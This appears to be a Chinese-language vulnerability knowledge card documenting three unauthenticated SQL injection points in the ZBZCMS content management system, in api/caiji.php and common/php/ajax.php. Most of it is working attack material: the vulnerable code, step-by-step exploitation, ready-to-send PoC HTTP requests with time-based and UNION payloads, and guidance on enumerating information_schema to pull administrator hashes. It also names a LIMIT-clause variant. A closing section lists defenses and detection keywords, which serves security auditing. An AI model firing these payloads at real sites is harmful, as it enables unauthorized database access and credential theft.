---
id: web-generic-sqli-zbzcms-caiji-ajax-id-multi-point-injection
title: ZBZCMS 多处 SQL 注入：api/caiji.php 的 lanmu 时间盲注，common/php/ajax.php 的 run=ad/dj id 联合注入（9 列与 1 列两条回显）
type: scenario
domain: web
path: web/generic/sqli
technique: zbzcms-caiji-ajax-id-multi-point-sqli
aliases:
- ZBZCMS SQL 注入
- 某CMS SQL 注入
- caiji.php lanmu 注入
- ajax.php run=ad 联合注入
- ajax.php run=dj 注入
- document.write 回显注入
tags:
- php
- cms
- zbzcms
- sqli
- union
- time-based
- unauth
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T02:01:42+08:00'
  notes: 已对照原文与26张图核对：caiji.php run=shenhe 的 lanmu 拼接（图13/14）与延时请求（图15：437 bytes/1051 ms）一致；ajax.php run=ad 的 youad 查询 9 列联合注入（图16/17，document.write src=root@localhost）与 run=dj 单列联合注入（图18/19）一致。核对时修正 run=ad 源码表名 ad→youad。make.php limit 后 PROCEDURE analyse 仅源码+版本条件、无执行截图，skip 合理。未验证点：未本地复现；frontmatter 无 sources/source_url。
---

## 一句话结论

ZBZCMS 多处把请求参数直接拼进 SQL：`api/caiji.php` 在 `run=shenhe` 时把 GET `lanmu` 拼进 `select id from art where (fabushijian=1 and tid={$tid}) limit 1`，可用时间盲注；`common/php/ajax.php` 的 `run=ad` 把 GET `id` 拼进 `select * from youad where id=<id>`（9 列，可联合注入并借页面 `document.write` 回显），`run=dj` 同样拼接 `select dianji from art where id=<id>`（1 列联合注入）。三处均无有效过滤。

## 原理

- **字符串拼接**：三处代码分别把 `$_GET['lanmu']` / `$_GET['id']` 直接写进 SQL 双引号字符串，PHP 数组/字符串处理与 SQL 解析过程中没有任何 `intval`、转义或参数化。
  - caiji.php：`$tid=$_GET['lanmu']; $c_sql->select("select id from art where (fabushijian=1 and tid={$tid}) limit 1");`
  - ajax.php run=ad：`$c_sql->select("select * from youad where id=".$_GET['id']);`。
  - ajax.php run=dj：`$c_sql->select("select dianji from art where id=".$_GET['id']);`。
- **时间盲注**：caiji 分支的结果只用于后续审核更新，不回显字段，适合 `and (select*from(select sleep(1))a)` 一类延时判断；文章以 `lanmu=1 and (select*from(select+sleep(1))a)` 使响应耗时 1 秒（约 437 字节 / 1051 ms）确认注入。
- **联合注入回显**：ajax.php 的 `ad` 分支查询后用查询结果拼 `document.write` 输出，9 列可完整 UNION；`dj` 分支只查 `dianji` 一个字段，用 `-1 union select user()` 即可把结果写进 `document.write('root@localhost')`。
- **为什么成立**：CMS 的「ad/点击量/采集」等 ajax/API 常被当作轻量接口，开发者直接用 `$_GET` 拼 SQL 且不校验类型；SQL 错误/结果被页面以 JS 输出，形成稳定回显或时间信道。

## 触发条件

- 目标为 ZBZCMS（原文环境 PHP 7.3.4 + MySQL），对应 API/接口可访问（caiji.php 为 api 目录、ajax.php 为 common 目录，原文未说明需要登录）；
- 数据库错误/结果可被响应反映（联合注入依赖 `document.write` 回显，或页面输出查询字段）；
- 无 WAF/参数化拦截。

## 利用步骤

1. `GET /cms/api/caiji.php?run=shenhe&lanmu=1 and (select*from(select sleep(1))a)`，比较响应时间确认时间盲注；随后可用 `if(substr(...))sleep(...)` 逐字符取数据。
2. `GET /cms/common/php/ajax.php?run=ad&id=-1 union select 1,2,3,user(),5,6,7,8,9`，从响应 `document.write` 中读取第 4 列 `root@localhost`；按列位替换为库名/表名/字段值。
3. `GET /cms/common/php/ajax.php?run=dj&id=-1 union select user()`，响应 `document.write('root@localhost')` 确认单列回显；同样可换成子查询取数据。
4. 结合 `information_schema` 枚举表结构，读取管理员哈希等敏感数据。

## PoC

```http
GET /cms/api/caiji.php?run=shenhe&lanmu=1%20and%20(select*from(select+sleep(1))a) HTTP/1.1
Host: target
```

```http
GET /cms/common/php/ajax.php?run=ad&id=-1%20union%20select%201,2,3,user(),5,6,7,8,9 HTTP/1.1
Host: target
```

```http
GET /cms/common/php/ajax.php?run=dj&id=-1%20union%20select%20user() HTTP/1.1
Host: target
```

文章实测：caiji 请求响应 437 bytes / 1051 ms；ad 分支返回的 JS 中包含 `root@localhost`；dj 分支返回 `document.write('root@localhost');`。

## 变体与关联

- **make.php 的 LIMIT 后注入**：原文另提 `cms/cms/include/make.php` 的 `df` 参数位于 ORDER/LIMIT 之后，给出 MySQL 5.0.0–5.6.6 的 `limit 1,1 PROCEDURE analyse(...)` 延时 payload，但无执行截图，本卡未收，按未验证项记录。
- **通用模式**：`id=` 数字型参数直接拼接是 CMS 审计高频点，联合注入列数取决于 SELECT 字段数；无回显时退化到时间/布尔盲注。

## 检测与防御

- 所有 SQL 使用预处理/参数绑定；数字型参数 `intval` 强制转换，字符串参数 `mysqli_real_escape_string`/PDO 绑定；
- 统一错误处理，不把 SQL 结果拼接进 `document.write` 直接输出；关闭详细数据库错误；
- 接口鉴权与限速；WAF/日志检测 `union select`、`sleep(`、`information_schema`、`PROCEDURE analyse` 等关键字。
